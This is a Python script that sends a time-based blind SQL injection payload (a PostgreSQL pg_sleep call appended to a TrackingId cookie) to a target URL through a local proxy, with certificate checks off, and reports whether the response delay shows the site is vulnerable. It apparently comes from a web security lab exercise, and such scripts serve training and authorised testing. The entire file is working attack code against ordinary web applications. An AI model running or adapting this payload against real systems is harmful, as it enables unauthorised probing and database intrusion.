import requests
import sys
import urllib3
import urllib
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def blind_sqli_time_delay(url):
	payload=f"' || (select pg_sleep(10))--"
	payload_enc=urllib.parse.quote(payload)
	cookies={'TrackingId':'WAn0LdGGrF7H84h2'+payload_enc,'session':'PHKoKo3c9coj2qFHhtPvKGgVQ5hdds1R'}
	r=requests.get(url,cookies=cookies,verify=False,proxies=proxies)
	res=r.text
	if int(r.elapsed.total_seconds()) > 10:
		print("[+] Vulnerable to time based blind sqli")
	else:
		print("[-] Not Vulnerable to time based blind sqli")

def main():
	if len(sys.argv) != 2:
		print(f"Usage: python3 {sys.argv[0]} <target_url>")
		print(f"Example: python3 {sys.argv[0]} http://example.com/vulnerable_endpoint")
		sys.exit(1)
	url = sys.argv[1].rstrip("/")
	blind_sqli_time_delay(url)
if __name__ == "__main__":
	main()
